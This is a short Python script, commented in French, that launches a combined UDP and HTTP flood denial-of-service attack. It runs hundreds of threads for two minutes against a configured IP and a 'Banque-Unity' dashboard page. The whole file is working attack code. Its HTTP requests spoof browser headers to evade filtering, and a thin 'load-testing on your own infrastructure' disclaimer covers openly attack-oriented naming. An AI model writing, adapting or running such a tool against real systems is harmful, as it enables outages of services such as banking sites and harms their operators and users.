import threading
import socket
import time
import random
import sys
import os
import requests
from concurrent.futures import ThreadPoolExecutor, as_completed

# Configuration
TARGET_IP = "192.168.1.104"
TARGET_PORT_HTTP = 8080  # Port pour l'attaque HTTP
TARGET_PORT_UDP = 8080    # Port pour l'attaque UDP (peut être le même)
ATTACK_DURATION = 120      # Durée en secondes
NB_THREADS_HTTP = 500      # Threads pour l'attaque HTTP
NB_THREADS_UDP = 200       # Threads pour l'attaque UDP

# Variable globale pour contrôler l'arrêt des attaques
stop_attack = False

# --- 1. ATTAQUE UDP FLOOD (pour saturer la bande passante) ---
def udp_flood(target_ip, target_port, packet_size=65507):
    """Envoie des paquets UDP de grande taille."""
    global stop_attack
    client = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    # Génère un paquet de données aléatoires de la taille spécifiée
    packet = random._urandom(packet_size)
    while not stop_attack:
        try:
            client.sendto(packet, (target_ip, target_port))
        except Exception:
            pass  # Ignorer les erreurs pour rester rapide
    client.close()

# --- 2. ATTAQUE HTTP FLOOD (pour saturer le serveur web) ---
def http_flood(target_url):
    """Envoie des requêtes HTTP GET de manière intensive."""
    global stop_attack
    while not stop_attack:
        try:
            # Envoie une requête avec des en-têtes aléatoires pour paraître légitime
            headers = {
                'User-Agent': random.choice([
                    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
                    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36',
                    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36'
                ]),
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                'Accept-Language': 'en-US,en;q=0.5',
                'Accept-Encoding': 'gzip, deflate',
                'Connection': 'keep-alive',
            }
            requests.get(target_url, headers=headers, timeout=1)
        except requests.exceptions.Timeout:
            # Un timeout est un bon signe, le serveur est en difficulté
            pass
        except requests.exceptions.ConnectionError:
            # Une erreur de connexion signifie que le serveur n'accepte plus de connexions
            pass
        except Exception:
            pass

# --- 3. FONCTION PRINCIPALE POUR LANCER LES ATTAQUES ---
def start_ddos(target_ip, http_port, udp_port, duration):
    """Lance les attaques HTTP et UDP en parallèle."""
    global stop_attack
    stop_attack = False
    target_url = f"http://{target_ip}:{http_port}/Banque-Unity/Dashboard.php"

    print(f"[+] Ciblage de {target_url}")
    print(f"[+] Lancement de {NB_THREADS_HTTP} threads HTTP et {NB_THREADS_UDP} threads UDP pendant {duration} secondes.")
    print("[+] Appuyez sur Ctrl+C pour arrêter l'attaque plus tôt.")

    # Lance les threads UDP
    udp_threads = []
    for _ in range(NB_THREADS_UDP):
        t = threading.Thread(target=udp_flood, args=(target_ip, udp_port))
        t.daemon = True  # Permet d'arrêter le thread quand le programme principal s'arrête
        t.start()
        udp_threads.append(t)

    # Lance les threads HTTP
    http_threads = []
    for _ in range(NB_THREADS_HTTP):
        t = threading.Thread(target=http_flood, args=(target_url,))
        t.daemon = True
        t.start()
        http_threads.append(t)

    # Laisse l'attaque tourner pendant la durée spécifiée
    try:
        time.sleep(duration)
    except KeyboardInterrupt:
        print("\n[!] Arrêt demandé par l'utilisateur.")
    finally:
        stop_attack = True
        print("[+] Signaux d'arrêt envoyés à tous les threads.")
        time.sleep(2)  # Laisse le temps aux threads de se terminer
        print("[+] Attaque terminée.")

if __name__ == "__main__":
    print("=== Outil de Test de Charge pour Banque Unity ===")
    print("Utilisation exclusive sur votre propre infrastructure.\n")

    # Vérification que le script est lancé avec les bons droits (root)
    if os.name == 'posix' and os.geteuid() != 0:
        print("[-] Ce script nécessite des privilèges root pour envoyer des paquets bruts.")
        print("    Relancez-le avec : sudo python3 ddos_unity.py")
        sys.exit(1)

    start_ddos(TARGET_IP, TARGET_PORT_HTTP, TARGET_PORT_UDP, ATTACK_DURATION)